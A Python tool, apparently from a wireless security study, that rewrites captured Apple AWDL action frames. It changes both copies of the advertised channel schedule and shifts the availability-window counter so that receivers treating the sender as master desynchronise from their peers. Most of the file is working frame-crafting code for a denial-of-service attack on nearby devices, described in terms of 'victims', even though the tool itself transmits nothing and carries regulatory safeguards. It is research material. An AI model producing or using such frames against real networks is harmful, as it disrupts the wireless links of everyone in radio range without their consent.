#!/usr/bin/env python3
"""Rewrite the channel schedule of a captured AWDL action frame, in place,
without changing a single length field.

This is the offline companion to the V12 arm of the election matrix. It takes a
capture, finds an AWDL frame carrying both the synchronisation element and an
election record, and produces a version of it whose advertised schedule points
somewhere else. It then re-parses its own output and reports what a receiver
would actually read, including whether a working link survives the rewrite.

FRAME STRUCTURE
    An AWDL action frame is a variable-length radiotap header, a 24-byte 802.11
    management header, a 16-byte AWDL fixed header, and then a chain of elements
    (see tlv_start_offset). Each element is a type byte, a 16-bit little-endian
    length, and the value. This file's own output and its identifiers call these
    elements TLVs; the two words mean the same thing throughout.

    Two election records travel in every election frame, and this tool preserves
    both of them byte for byte. They are described here because they are what
    makes such a frame worth rewriting: everything not under test must stay
    identical to a frame the receiver has already accepted.

      Element 5, the version-1 record, 21 bytes of value: hop distance at value
      offset 3, elected leader at 5, leader metric at 11, sender metric at 15.

      Element 24, the version-2 record, 40 bytes of value: elected leader at
      value offset 0, the neighbour credited with that leader at 6, election
      counter at 12, hop distance at 16, leader metric at 20, sender metric at
      24, sender counter at 36.

    A hop distance of zero claims leadership, one records direct reception of
    the leader's own frame, and two records reception through a neighbour.

    What this file edits is element 4 and element 18, and nothing else.

TWO INDEPENDENT LEVERS
    They exercise two different code paths in the receiver, and only one of them
    is likely to work against any given implementation.

  LEVER 1  the channel sequence itself. There are TWO copies of it in every
           frame and both must agree:
             - element 18, Channel Sequence, a 41-byte value, standalone
             - the sequence EMBEDDED inside element 4, Sync Parameters, at value
               offset 33. Wireshark's dissector shows this: awdl_tag_sync_params()
               consumes 33 bytes of fixed fields and then calls
               awdl_tag_channel_sequence() on the remainder.
           Rewriting only one of them produces a frame that says two different
           things, and the copy a receiver uses for its timing may be the one
           left untouched, which makes any experimental result uninterpretable.

  LEVER 2  the availability-window phase. Element 4 value offset 29 is the
           master's AW counter. OWL's rx.c reads it at exactly offset 29 and
           feeds it to awdl_sync_update_last(), which sets the local aw_counter,
           but ONLY if the sender is the elected synchronisation master. The
           slot index a node uses to look up its own channel sequence is
           (aw_counter / presence_mode) % 16. So moving the counter by
           presence_mode * k rotates the receiver k slots through its OWN,
           unmodified sequence. This works even against an implementation that
           refuses to adopt a foreign channel list.

    Set the two arms independently. They are separate experimental conditions
    and confounding them makes neither readable.

Layouts confirmed against, not assumed from:
  - OWL src/frame.h, src/channel.h, src/channel.c, src/rx.c, src/schedule.c
  - Wireshark epan/dissectors/packet-awdl.c, awdl_tag_channel_sequence() and
    awdl_tag_sync_params()

SAFETY
    This file TRANSMITS NOTHING. Input is a capture file, output is bytes and
    text on stdout. It opens no socket and touches no interface, so it can be
    run anywhere.

    It does, however, produce frames intended for transmission by something
    else, and two safety properties are built in for that reason.

    Regulatory. rewrite_channel_sequence refuses to target a channel outside
    PERMITTED_CHANNELS, the set allocated for radio LAN use in the regulatory domain
    the study ran in, and verify() flags any frame whose schedule visits one.
    --allow-illegal-channel exists and should not be used. Separately, if you do
    transmit the output, remember what the study itself did: it injected at
    1.00 dBm, 22 dB below the 23 dBm indoor ceiling for the channel used. This
    file does not set transmit power; set it, verify it came down, and never
    raise it.

    Reach. An AWDL frame accepted as a master claim affects every Apple device
    in radio range, not only the devices under test. Check the room before
    transmitting anything derived from this tool's output.

REQUIREMENTS
    Python 3.10 or newer. The X | None annotation syntax is used, and
    `from __future__ import annotations` is imported.
    Standard library only. No scapy, no third-party dependencies.
    No root, no radio, no device: one capture file is the whole input. The
    minimal pcap and pcapng reader is included for exactly that reason.

USAGE
    python3 awdl_chanseq_rewrite.py <capture.pcap[ng]> [channel] [phase_slots]

    channel defaults to 6 and phase_slots to 0. Exits 2 with the usage line and
    this docstring if no capture file is given.

    A realistic run against a capture that already visits channel 6:

      python3 awdl_chanseq_rewrite.py capture.pcapng 6 1

    That prints, in order: the original frame as captured; the rewritten frame
    with every active slot moved to channel 6 and the availability window phase
    advanced by one slot; every byte that changed; a partial-overlap control
    with the two social slots left in place; the residual-path analysis for
    every phase shift from 1 to 15; the phase-only arm with the channel list
    untouched; and the residual path left by the channel arm alone.

    The number that matters is the last one. A surviving overlap is not a denial
    of service: it is a fully working link at a reduced duty cycle, and a denial
    of service claim requires the overlap list to be empty.

    The target channel must be one the capture's own schedule already visits,
    because the slot bytes are copied from the frame rather than invented. If it
    is not, the tool refuses and names the channels the frame does visit.
"""

from __future__ import annotations

import struct
import sys
from dataclasses import dataclass
from typing import Iterator, Sequence

# ---------------------------------------------------------------------------
# Constants, all confirmed from source
# ---------------------------------------------------------------------------

AWDL_CHANSEQ_LENGTH = 16          # channel.h: #define AWDL_CHANSEQ_LENGTH 16
AWDL_SYNC_PARAMS_TLV = 4
AWDL_ELECTION_PARAMS_TLV = 5
AWDL_CHAN_SEQ_TLV = 18
AWDL_ELECTION_PARAMS_V2_TLV = 24

# packet-awdl.c: AWDL_CHANSEQ_ENC_{CHANNELNUMBER,LEGACY,OPCLASS}
ENC_SIMPLE, ENC_LEGACY, ENC_OPCLASS = 0, 1, 3
ENC_SIZE = {ENC_SIMPLE: 1, ENC_LEGACY: 2, ENC_OPCLASS: 2}

# Offset of the embedded channel sequence inside the TLV 4 value.
# Derived by summing the fixed fields dissected by awdl_tag_sync_params():
#   0 tx_chan(1) 1 tx_counter(2) 3 master_chan(1) 4 guard_time(1)
#   5 aw_period(2) 7 af_period(2) 9 flags(2) 11 aw_ext_len(2) 13 aw_cmn_len(2)
#   15 aw_remaining(2) 17 ext_min(1) 18 ext_max_multi(1) 19 ext_max_uni(1)
#   20 ext_max_af(1) 21 master_addr(6) 27 presence_mode(1) 28 unknown(1)
#   29 awcounter(2) 31 apbeaconalignment(2)  ->  33
SYNC_CHANSEQ_OFFSET = 33
SYNC_NEXT_AW_CHAN = 0
SYNC_MASTER_CHAN = 3
SYNC_PRESENCE_MODE = 27
SYNC_AW_COUNTER = 29
SYNC_MASTER_ADDR = 21

# Chanseq sub-header, identical in both TLVs (struct awdl_chanseq in frame.h)
CS_COUNT, CS_ENC, CS_DUP, CS_STEP, CS_FILL = 0, 1, 2, 3, 4
CS_SLOTS = 6

# Operating classes as Apple uses them (channel.h CHAN_OPCLASS_* macros, plus
# what the capture actually contains: slot 0 is 132/0x79, opclass 121 = 5 GHz
# 20 MHz channels 100-140).
OPCLASS_2GHZ = 0x51   # 81,  channel 6
OPCLASS_5GHZ = 0x80   # 128, channels 44 and 149
OPCLASS_DFS = 0x79    # 121, channels 100-140

# The channels allocated for radio LAN use in the regulatory domain this study
# ran in: 1-13 (2.4 GHz), 36-48 U-NII-1 indoor, 52-64 U-NII-2A DFS, 100-140
# U-NII-2C DFS. Channel 149 and above are NOT allocated there: never target
# them. Adjust this set to your own domain before targeting anything.
# The label the verdict prints beside an illegal channel. XA is the
# placeholder this release uses for the study's own regulatory domain, which is
# replaced throughout this release; see docs/DATA.md. Change it
# alongside PERMITTED_CHANNELS when you adjust the set to your own domain.
REGDOM_LABEL = "XA"

PERMITTED_CHANNELS = set(range(1, 14)) | {36, 40, 44, 48, 52, 56, 60, 64} | set(range(100, 141, 4))


def default_opclass(channel: int) -> int:
    """The operating class byte to pair with a channel number when synthesising.

    channel  the channel number. Returns 0x51 for 2.4 GHz, 0x79 for the DFS
    range 100-140, and 0x80 otherwise, matching OWL's CHAN_OPCLASS_* macros.

    Only used when a slot must be built from nothing, which the rewriter avoids
    wherever a donor slot exists in the frame.
    """
    if channel <= 14:
        return OPCLASS_2GHZ
    if 100 <= channel <= 140:
        return OPCLASS_DFS
    return OPCLASS_5GHZ


class FrameError(Exception):
    """A frame cannot be parsed, or a rewrite would produce a meaningless frame.

    Raised rather than returning a damaged frame. Every use is a refusal to
    guess: a missing element, a truncated schedule, an unknown encoding, a
    channel with no donor slot, or a regulatory violation.
    """
    pass


# ---------------------------------------------------------------------------
# Frame navigation
# ---------------------------------------------------------------------------

def tlv_start_offset(frame: bytes) -> int:
    """Absolute offset of the first element in a frame.

    frame  a captured frame, with or without a radiotap header in front.

    Returns the offset. Raises FrameError if the frame is too short to hold the
    headers.

    radiotap (variable, it_len is a 16-bit little-endian field at offset 2, and
    it is only treated as present when the first two bytes are 00 00 and the
    length is a plausible 8 to 128) + 802.11 header (24) + struct awdl_action
    (16: category, oui[3], type, version, subtype, reserved, phy_tx[4],
    target_tx[4]).
    """
    off = 0
    if len(frame) >= 4 and frame[0] == 0x00 and frame[1] == 0x00:
        (it_len,) = struct.unpack_from("<H", frame, 2)
        if 8 <= it_len <= 128:
            off = it_len
    off += 24 + 16
    if off >= len(frame):
        raise FrameError("frame too short for 802.11 + AWDL headers")
    return off


def iter_tlvs(frame: bytes, start: int | None = None) -> Iterator[tuple[int, int, int]]:
    """Yield (type, value_offset, value_length) for each element in the chain.

    frame  the captured frame.
    start  where to begin, or None to compute it with tlv_start_offset.

    Each element is a 1-byte type, a 2-byte little-endian length, then the
    value; value_offset is absolute within the frame. The walk stops rather than
    raising at the first declared length that runs past the end, because our own
    injected frames carry four trailing bytes of stale FCS that parse as junk.
    """
    i = tlv_start_offset(frame) if start is None else start
    while i + 3 <= len(frame):
        t = frame[i]
        (ln,) = struct.unpack_from("<H", frame, i + 1)
        if i + 3 + ln > len(frame):
            break                      # trailing junk; our own frames have 4 such bytes
        yield t, i + 3, ln
        i += 3 + ln


def find_tlv(frame: bytes, want: int) -> tuple[int, int]:
    """Locate one element by type.

    frame  the captured frame.
    want   the element type number, e.g. 4, 5, 18 or 24.

    Returns (value_offset, value_length), the offset absolute within the frame.
    Raises FrameError when the element is not present, rather than returning a
    sentinel, so a caller cannot accidentally rewrite offset zero.
    """
    for t, voff, vlen in iter_tlvs(frame):
        if t == want:
            return voff, vlen
    raise FrameError(f"TLV {want} not present")


# ---------------------------------------------------------------------------
# Channel sequence decode / encode
# ---------------------------------------------------------------------------

@dataclass
class ChanSeq:
    """One decoded channel schedule, in whichever encoding it was written in.

    Fields are the six-byte sub-header, identical in both copies (struct
    awdl_chanseq in OWL's frame.h), plus the literal per-slot bytes:

      count_byte  slot count minus one; 0x0f means 16 slots
      encoding    0 simple, 1 legacy, 3 opclass
      duplicate   duplicate count, must be 0
      step        step count, must equal presence_mode - 1
      fill        fill channel, must be 0xffff
      raw         the per-slot bytes exactly as they appear on the wire, so a
                  slot can be copied between positions without ever being
                  interpreted
    """
    count_byte: int
    encoding: int
    duplicate: int
    step: int
    fill: int
    raw: list[bytes]                 # the literal per-slot bytes, as on the wire

    @property
    def n_slots(self) -> int:
        return self.count_byte + 1   # packet-awdl.c: "channel list length is +1"

    @property
    def slot_size(self) -> int:
        return ENC_SIZE[self.encoding]

    def channel_of(self, raw: bytes) -> int:
        """Which byte of a slot is the channel number depends on the encoding.

        packet-awdl.c: ENC_LEGACY says 'channel number is 2nd byte',
        ENC_OPCLASS says 'channel number is 1st byte'.  Getting this backwards
        silently produces a frame that points at an operating class.
        """
        if self.encoding == ENC_SIMPLE:
            return raw[0]
        if self.encoding == ENC_LEGACY:
            return raw[1]
        return raw[0]

    def qualifier_of(self, raw: bytes) -> int:
        """The other byte: legacy flags (band/bandwidth/control) or operating class."""
        if self.encoding == ENC_SIMPLE:
            return 0
        return raw[0] if self.encoding == ENC_LEGACY else raw[1]

    def slots(self) -> list[tuple[int, int]]:
        """[(channel, qualifier)] for every slot, in order."""
        return [(self.channel_of(r), self.qualifier_of(r)) for r in self.raw]

    def channels(self) -> list[int]:
        """The channel number of every slot, in order. Zero means no presence."""
        return [self.channel_of(r) for r in self.raw]

    def make_slot(self, channel: int, qualifier: int) -> bytes:
        """Synthesise slot bytes for a channel, in this sequence's own encoding.

        A last resort. Copying a donor slot the frame already contains is always
        preferred, because in the legacy encoding the qualifier byte is an
        undocumented band and bandwidth bitfield that cannot be guessed.
        """
        if self.encoding == ENC_SIMPLE:
            return bytes([channel & 0xFF])
        if self.encoding == ENC_LEGACY:
            return bytes([qualifier & 0xFF, channel & 0xFF])
        return bytes([channel & 0xFF, qualifier & 0xFF])


def decode_chanseq(buf: bytes, off: int) -> ChanSeq:
    """Decode a channel schedule at a given offset.

    buf  the frame.
    off  absolute offset of the six-byte schedule sub-header: count byte at +0,
         encoding at +1, duplicate at +2, step at +3, fill (u16) at +4, slots
         from +6.

    Returns a ChanSeq. Raises FrameError on a truncated header, an unknown
    encoding byte, or a slot list that runs past the end of the frame.
    """
    if off + CS_SLOTS > len(buf):
        raise FrameError("truncated channel sequence header")
    count = buf[off + CS_COUNT]
    enc = buf[off + CS_ENC]
    dup = buf[off + CS_DUP]
    step = buf[off + CS_STEP]
    (fill,) = struct.unpack_from("<H", buf, off + CS_FILL)
    size = ENC_SIZE.get(enc)
    if size is None:
        raise FrameError(f"unknown channel encoding {enc}")
    raw: list[bytes] = []
    p = off + CS_SLOTS
    for _ in range(count + 1):
        if p + size > len(buf):
            raise FrameError("truncated channel slot list")
        raw.append(buf[p:p + size])
        p += size
    return ChanSeq(count, enc, dup, step, fill, raw)


def encode_slots_into(buf: bytearray, off: int, cs: ChanSeq, raw_slots: Sequence[bytes]) -> None:
    """Overwrite a slot list in place. Never changes any length.

    buf        the frame being edited, modified in place.
    off        absolute offset of the schedule sub-header.
    cs         the ChanSeq decoded from that offset, for its slot count and
               width.
    raw_slots  the new slot bytes, one per existing slot.

    Returns None. Raises FrameError if the number of slots or the width of any
    slot does not match what is already there, which is the guarantee that no
    length field can be disturbed.
    """
    if len(raw_slots) != cs.n_slots:
        raise FrameError(f"expected {cs.n_slots} slots, got {len(raw_slots)}")
    size = cs.slot_size
    p = off + CS_SLOTS
    for r in raw_slots:
        if len(r) != size:
            raise FrameError(f"slot is {len(r)} B, encoding {cs.encoding} needs {size} B")
        buf[p:p + size] = r
        p += size


def donor_slot(cs: ChanSeq, channel: int) -> bytes | None:
    """Find a slot ALREADY in this sequence that sits on `channel`.

    cs       the decoded schedule.
    channel  the target channel number.

    Returns the slot's literal bytes, or None when no slot sits on that channel.

    This is the whole method of the project applied to one field: do not
    synthesise a slot, copy one the receiver has already accepted from a genuine
    device. It matters more here than anywhere else, because the legacy
    encoding's first byte is an undocumented band, bandwidth and control
    bitfield (observed: 0x2b on the 2.4 GHz slot, 0x1d on the 5 GHz 80 MHz
    slots, 0x1b on the DFS slot) and because in the legacy encoding the number
    is the 80 MHz CENTRE index and not the primary channel: the same physical
    schedule appears as 44 in element 18 and as 46 in element 4. Guessing either
    produces a frame that means something other than what was intended.
    """
    for r in cs.raw:
        if cs.channel_of(r) == channel:
            return r
    return None


def check_acceptance(cs: ChanSeq, presence_mode: int, where: str) -> list[str]:
    """Reproduce OWL awdl_handle_chanseq_tlv()'s sanity checks.

    cs             the decoded schedule.
    presence_mode  element 4 value offset 27, needed because the step count must
                   equal presence_mode - 1.
    where          a label naming which copy is being checked, for the messages.

    Returns a list of problem strings, empty when the schedule would be
    accepted. Raises nothing.

    Any one of these failing makes OWL return RX_UNEXPECTED_VALUE, which makes
    awdl_rx_action() abandon the WHOLE frame, election elements included. So a
    malformed channel sequence does not merely fail to move the receiver, it
    silently destroys the master claim as well, and the run then measures our
    own broken frame.
    """
    problems = []
    if cs.n_slots != AWDL_CHANSEQ_LENGTH:
        problems.append(f"{where}: count byte {cs.count_byte:#04x} gives {cs.n_slots} slots, must be 16 (count byte 0x0f)")
    if cs.duplicate != 0:
        problems.append(f"{where}: duplicate_count {cs.duplicate} must be 0")
    if cs.step + 1 != presence_mode:
        problems.append(f"{where}: step_count {cs.step} must equal presence_mode-1 ({presence_mode - 1})")
    if cs.fill != 0xFFFF:
        problems.append(f"{where}: fill_channel {cs.fill:#06x} must be 0xffff")
    if cs.encoding not in ENC_SIZE:
        problems.append(f"{where}: encoding {cs.encoding} unsupported")
    return problems


# ---------------------------------------------------------------------------
# THE REWRITER
# ---------------------------------------------------------------------------

def rewrite_channel_sequence(
    frame: bytes,
    channel: int,
    opclass: int | None = None,
    keep_slots: Sequence[int] = (),
    aw_counter_shift_slots: int = 0,
    preserve_nulls: bool = True,
    allow_illegal_channel: bool = False,
) -> bytes:
    """Return a copy of `frame` whose advertised schedule points at `channel`.

    Rewrites BOTH copies of the schedule, the standalone element 18 and the copy
    embedded in element 4 at value offset 33, each in its own encoding, and
    brings the two scalar channel fields in element 4 into agreement with them.
    Optionally also moves the availability window phase.

    Raises FrameError on a regulatory violation, a missing or truncated element
    4, a presence_mode of zero, a target channel with no donor slot in a legacy
    encoding, or two copies that disagree about how many slots they have.

    frame                 the captured frame.
    channel               target channel for every rewritten slot
    opclass               operating class byte; defaults to 0x51 for 2.4 GHz,
                          0x80 for 5 GHz, matching OWL's CHAN_OPCLASS_* macros
    keep_slots            slot indices left on the ORIGINAL channel.  Use this to
                          build a deliberate partial overlap: any slot the
                          receiver and its peer still share is a residual path
                          and a denial of service will leak through it.  Slots 0
                          and 10 are the multicast and social availability
                          windows (OWL awdl_is_multicast_eaw), so keeping
                          {0, 10} is the "discovery survives, bulk transfer does
                          not" condition.
    aw_counter_shift_slots
                          add presence_mode * k to element 4 value offset 29,
                          rotating the receiver k slots through whatever
                          sequence it is actually using.  Set the channel arm
                          and this arm independently; they are separate
                          experimental conditions and must not be confounded.
    preserve_nulls        leave slots whose channel is 0 as 0.  A null slot means
                          no AWDL presence in that slot, so the radio is free for
                          infrastructure Wi-Fi.  In the captured frame 10 of the
                          16 slots are null.  Overwriting them changes the
                          receiver's DUTY CYCLE as well as its channel, and any
                          resulting failure could not then be attributed to the
                          channel move.  Keep this True for the experiment; set
                          it False only when deliberately testing duty cycle.
    allow_illegal_channel bypass the regulatory whitelist.  Do not.

    Every length field is preserved: this function only overwrites bytes that
    already exist.  The returned buffer has exactly len(frame) bytes, and an
    assertion at the end enforces that before it is handed back.
    """
    if not allow_illegal_channel and channel not in PERMITTED_CHANNELS:
        raise FrameError(
            f"channel {channel} is not RLAN-allocated in the regulatory domain used for this study; permitted: "
            f"{sorted(PERMITTED_CHANNELS)}. Channel 149 and above are prohibited."
        )
    if opclass is None:
        opclass = default_opclass(channel)

    buf = bytearray(frame)

    # --- TLV 4: presence mode, then the embedded sequence, then the scalars ---
    sync_off, sync_len = find_tlv(bytes(buf), AWDL_SYNC_PARAMS_TLV)
    presence_mode = buf[sync_off + SYNC_PRESENCE_MODE]
    if presence_mode == 0:
        raise FrameError("TLV 4 presence_mode is 0; refusing to divide by it")

    embedded_off = sync_off + SYNC_CHANSEQ_OFFSET
    if embedded_off + CS_SLOTS > sync_off + sync_len:
        raise FrameError(f"TLV 4 value is {sync_len} B, too short to hold a channel sequence at +33")
    cs_sync = decode_chanseq(bytes(buf), embedded_off)

    # Resolve the donor slot by INDEX, not by channel number.
    #
    # The two sequences describe the same physical schedule slot for slot, but
    # they number the channels differently: in the capture, slot 2 is "44" in
    # element 18 (opclass encoding, primary channel) and "46" in element 4
    # (legacy encoding, 80 MHz centre index).  Searching element 4 for the
    # number 44 finds nothing.  So find the slot index in element 18, whose
    # numbering is the real channel number, and then take the donor bytes from
    # that same index in each sequence.
    ref_idx: int | None = None
    cs_18: ChanSeq | None = None
    cs_off = cs_len = -1
    try:
        cs_off, cs_len = find_tlv(bytes(buf), AWDL_CHAN_SEQ_TLV)
        cs_18 = decode_chanseq(bytes(buf), cs_off)
        for i, c in enumerate(cs_18.channels()):
            if c == channel:
                ref_idx = i
                break
    except FrameError:
        cs_18 = None

    if ref_idx is not None:
        donor = cs_sync.raw[ref_idx]
    else:
        donor = donor_slot(cs_sync, channel)
    if donor is None or (ref_idx is None and cs_sync.channel_of(donor) != channel):
        if cs_sync.encoding == ENC_LEGACY:
            visits = sorted({c for c in (cs_18.channels() if cs_18 else cs_sync.channels()) if c})
            raise FrameError(
                f"no slot on channel {channel} anywhere in this frame. The TLV 4 sequence uses "
                f"the legacy encoding, whose first byte is an undocumented band/bandwidth "
                f"bitfield and whose channel number is an 80 MHz centre index, so synthesising "
                f"a slot would be a guess. Pick a channel the frame already visits ({visits}), "
                f"or capture a template frame from a device that uses the target channel."
            )
        donor = cs_sync.make_slot(channel, opclass)

    def _pick(cs: ChanSeq, i: int, r: bytes, d: bytes) -> bytes:
        if i in keep_slots:
            return r
        if preserve_nulls and cs.channel_of(r) == 0:
            return r
        return d

    new_raw = [_pick(cs_sync, i, r, donor) for i, r in enumerate(cs_sync.raw)]
    encode_slots_into(buf, embedded_off, cs_sync, new_raw)

    # The two scalar channel fields must agree with the sequence, or the frame
    # asserts that the master is parked somewhere the sequence never visits.
    # next_aw_channel is expressed as a plain channel number (observed 0x2c = 44).
    if 0 not in keep_slots:
        buf[sync_off + SYNC_NEXT_AW_CHAN] = channel & 0xFF
    if buf[sync_off + SYNC_MASTER_CHAN] != 0:
        # Leave a zero master_channel alone: it is zero in the real frames we
        # captured, and writing a value into a field the sender leaves empty is
        # a deviation from the template we have no reason to make.
        buf[sync_off + SYNC_MASTER_CHAN] = channel & 0xFF

    # --- Lever 2: the availability-window phase ---
    if aw_counter_shift_slots:
        (aw,) = struct.unpack_from("<H", buf, sync_off + SYNC_AW_COUNTER)
        # awdl_sync_update_last() masks the low two bits (aw_counter & 0xfffc),
        # so the addressable granularity is one EAW = presence_mode AWs.
        shifted = (aw + presence_mode * aw_counter_shift_slots) & 0xFFFF
        struct.pack_into("<H", buf, sync_off + SYNC_AW_COUNTER, shifted)

    # --- TLV 18: the standalone copy, which must describe the same schedule ---
    if cs_18 is None:
        # Absent is legal: the victim synthesises one from TLV 4, which we have
        # already rewritten.  Nothing further to do.
        return bytes(buf)

    if cs_18.n_slots != cs_sync.n_slots:
        raise FrameError(
            f"TLV 18 has {cs_18.n_slots} slots but the sequence embedded in TLV 4 has "
            f"{cs_sync.n_slots}; refusing to produce a self-contradictory frame"
        )
    # The two sequences legitimately use DIFFERENT encodings in real traffic
    # (observed: TLV 4 embedded = legacy/1, TLV 18 = opclass/3), so they are not
    # byte-identical and must each be rewritten in their own encoding.
    donor18 = cs_18.raw[ref_idx] if ref_idx is not None else donor_slot(cs_18, channel)
    if donor18 is None:
        if cs_18.encoding == ENC_LEGACY:
            raise FrameError(f"no existing slot on channel {channel} in TLV 18 (legacy encoding)")
        donor18 = cs_18.make_slot(channel, opclass)
    new_raw_18 = [_pick(cs_18, i, r, donor18) for i, r in enumerate(cs_18.raw)]
    encode_slots_into(buf, cs_off, cs_18, new_raw_18)

    assert len(buf) == len(frame), "length changed; this is a bug, do not transmit"
    return bytes(buf)


def overlap(peer_channels: Sequence[int], victim_channels: Sequence[int], shift: int) -> list[int]:
    """Slots in which the receiver and its peer are still on the same channel.

    peer_channels    the peer's channel per slot.
    victim_channels  the receiver's channel per slot.
    shift            how many slots the receiver's sequence is rotated by.

    Returns the list of slot indices that still match. Raises nothing.

    This is the residual path.  OWL's awdl_can_send_unicast_in() calls
    awdl_same_channel_as_peer(), which compares its own slot channel to the
    peer's slot channel and defers the frame to the next slot if they differ.
    It never gives up.  So any slot that still matches is not a degraded link,
    it is a fully working link at a reduced duty cycle, and TCP simply runs
    slower over it.  A denial of service claim requires this list to be EMPTY.

    A null slot (channel 0) means no AWDL presence, so it can never overlap.
    """
    n = len(peer_channels)
    out = []
    for i in range(n):
        p = peer_channels[i]
        v = victim_channels[(i + shift) % n]
        if p and v and p == v:
            out.append(i)
    return out


def best_phase_shift(channels: Sequence[int]) -> tuple[int, list[int]]:
    """The phase shift that leaves the fewest overlapping slots.

    channels  the channel per slot of the sequence both devices are following.

    Returns (shift, overlapping_slot_indices), stopping at the first shift that
    leaves no overlap at all.

    Real sequences are sparse: the captured one has 6 active slots out of 16 and
    no two adjacent active slots, so a shift of a single slot can drive the
    overlap to zero.  That is a two-byte edit.
    """
    best_k, best_ov = 0, list(range(len(channels)))
    for k in range(1, len(channels)):
        ov = overlap(channels, channels, k)
        if len(ov) < len(best_ov):
            best_k, best_ov = k, ov
        if not ov:
            break
    return best_k, best_ov


def shift_aw_phase_only(frame: bytes, slots: int) -> bytes:
    """Lever 2 in isolation: move the phase, touch no channel.

    frame  the captured frame.
    slots  how many slots to rotate the receiver by.

    Returns a new frame of exactly the same length. Only element 4 value offset
    29, the two-byte availability window counter, is changed, advanced by
    presence_mode * slots with 16-bit wraparound. Raises FrameError if element 4
    is absent.

    This is the arm that survives a receiver which refuses to adopt a foreign
    channel list, because it manipulates the index into the receiver's own list
    rather than replacing the list.
    """
    buf = bytearray(frame)
    sync_off, _ = find_tlv(bytes(buf), AWDL_SYNC_PARAMS_TLV)
    presence_mode = buf[sync_off + SYNC_PRESENCE_MODE] or 4
    (aw,) = struct.unpack_from("<H", buf, sync_off + SYNC_AW_COUNTER)
    struct.pack_into("<H", buf, sync_off + SYNC_AW_COUNTER,
                     (aw + presence_mode * slots) & 0xFFFF)
    assert len(buf) == len(frame)
    return bytes(buf)


# ---------------------------------------------------------------------------
# VERIFICATION: re-parse the output and print what a victim would actually read
# ---------------------------------------------------------------------------

def verify(frame: bytes, label: str = "frame", out=sys.stdout) -> bool:
    """Re-parse a frame from scratch and print what a receiver would read.

    frame  the frame to check, normally the OUTPUT of rewrite_channel_sequence
           and never the assumptions that produced it.
    label  a heading for the printed block.
    out    where to print, default stdout.

    Returns True if the frame would survive OWL-style validation, visits no
    channel outside the regulatory whitelist, and its two channel sequences
    agree about which slots are active.  Raises nothing: a frame it cannot parse
    is reported and returns False.

    Prints the element list, the element 4 scalars, the availability window
    counter and the slot index it selects, both decoded sequences with their
    encodings, and the distinct channels visited.
    """
    ok = True
    print(f"=== {label} ({len(frame)} bytes) ===", file=out)

    tlvs = list(iter_tlvs(frame))
    print("TLVs: " + ", ".join(f"{t}({vl}B)" for t, _, vl in tlvs), file=out)

    try:
        sync_off, sync_len = find_tlv(frame, AWDL_SYNC_PARAMS_TLV)
    except FrameError as e:
        print(f"  FAIL {e}", file=out)
        return False

    presence_mode = frame[sync_off + SYNC_PRESENCE_MODE]
    (aw,) = struct.unpack_from("<H", frame, sync_off + SYNC_AW_COUNTER)
    master = ":".join(f"{b:02x}" for b in frame[sync_off + SYNC_MASTER_ADDR:sync_off + SYNC_MASTER_ADDR + 6])
    slot_index = (aw // presence_mode) % AWDL_CHANSEQ_LENGTH if presence_mode else -1

    print(f"TLV 4  Sync Parameters, value {sync_len} B", file=out)
    print(f"  next_aw_channel  = {frame[sync_off + SYNC_NEXT_AW_CHAN]}", file=out)
    print(f"  master_channel   = {frame[sync_off + SYNC_MASTER_CHAN]}", file=out)
    print(f"  master_addr      = {master}", file=out)
    print(f"  presence_mode    = {presence_mode}", file=out)
    print(f"  aw_counter       = {aw}  -> EAW slot index {slot_index}", file=out)

    seqs: dict[str, ChanSeq] = {}
    try:
        cs_sync = decode_chanseq(frame, sync_off + SYNC_CHANSEQ_OFFSET)
        seqs["TLV 4 embedded"] = cs_sync
    except FrameError as e:
        print(f"  FAIL embedded sequence: {e}", file=out)
        return False

    try:
        cs_off, cs_len = find_tlv(frame, AWDL_CHAN_SEQ_TLV)
        seqs["TLV 18"] = decode_chanseq(frame, cs_off)
        print(f"TLV 18 Channel Sequence, value {cs_len} B", file=out)
    except FrameError:
        print("TLV 18 absent (victim will synthesise from TLV 4)", file=out)

    enc_name = {ENC_SIMPLE: "simple", ENC_LEGACY: "legacy", ENC_OPCLASS: "opclass"}
    for where, cs in seqs.items():
        print(f"  {where}: count_byte={cs.count_byte:#04x} -> {cs.n_slots} slots, "
              f"enc={cs.encoding} ({enc_name.get(cs.encoding, '?')}), dup={cs.duplicate}, "
              f"step={cs.step}, fill={cs.fill:#06x}", file=out)
        pretty = ", ".join(f"{i}:{c}/{q:#04x}" for i, (c, q) in enumerate(cs.slots()))
        print(f"    slots: {pretty}", file=out)
        print(f"    channels: {cs.channels()}", file=out)
        for p in check_acceptance(cs, presence_mode, where):
            print(f"    REJECT {p}", file=out)
            ok = False

    if len(seqs) == 2:
        a, b = seqs["TLV 4 embedded"], seqs["TLV 18"]
        # The two copies use different encodings in genuine traffic and their
        # channel NUMBERS also differ legitimately: legacy carries the 80 MHz
        # centre index (46) where opclass carries the primary (44).  So compare
        # the shape of the schedule, which slots are active and which are null,
        # and never the numbers.
        occ_a = [c != 0 for c in a.channels()]
        occ_b = [c != 0 for c in b.channels()]
        if occ_a != occ_b:
            print("    REJECT TLV 4 and TLV 18 disagree about WHICH slots are active", file=out)
            ok = False
        elif a.channels() != b.channels():
            print(f"    note: same slot occupancy, different numbering "
                  f"(TLV4 {a.channels()} vs TLV18 {b.channels()}) -- expected when "
                  f"legacy carries 80 MHz centre indices", file=out)
        else:
            print("    consistent: TLV 4 embedded == TLV 18", file=out)

    cs_any = seqs.get("TLV 18", next(iter(seqs.values())))
    chans = cs_any.channels()
    if 0 <= slot_index < len(chans):
        cur = chans[slot_index]
        print(f"  => at this aw_counter the schedule selects slot {slot_index}"
              f"{' [multicast EAW]' if slot_index in (0, 10) else ''}, channel "
              f"{cur if cur else 'NULL (radio off / no AWDL presence)'}", file=out)
    active = sorted({c for c in chans if c})
    print(f"  => distinct channels visited: {active}", file=out)

    illegal = sorted({c for c in cs_any.channels() if c and c not in PERMITTED_CHANNELS})
    if illegal:
        print(f"    REGULATORY illegal in {REGDOM_LABEL}: {illegal}", file=out)
        ok = False

    print(f"  verdict: {'ACCEPTABLE' if ok else 'WOULD BE REJECTED'}", file=out)
    return ok


def diff(a: bytes, b: bytes, out=sys.stdout) -> None:
    """Print every byte that changed between two frames.

    a, b  the original and the rewritten frame.

    Returns None. A length change is reported as such and nothing further is
    printed, because a frame whose length has moved must not be transmitted.
    Run this before transmitting anything.
    """
    if len(a) != len(b):
        print(f"LENGTH CHANGED {len(a)} -> {len(b)}: do not transmit", file=out)
        return
    changed = [(i, a[i], b[i]) for i in range(len(a)) if a[i] != b[i]]
    print(f"{len(changed)} bytes changed, length preserved at {len(a)}", file=out)
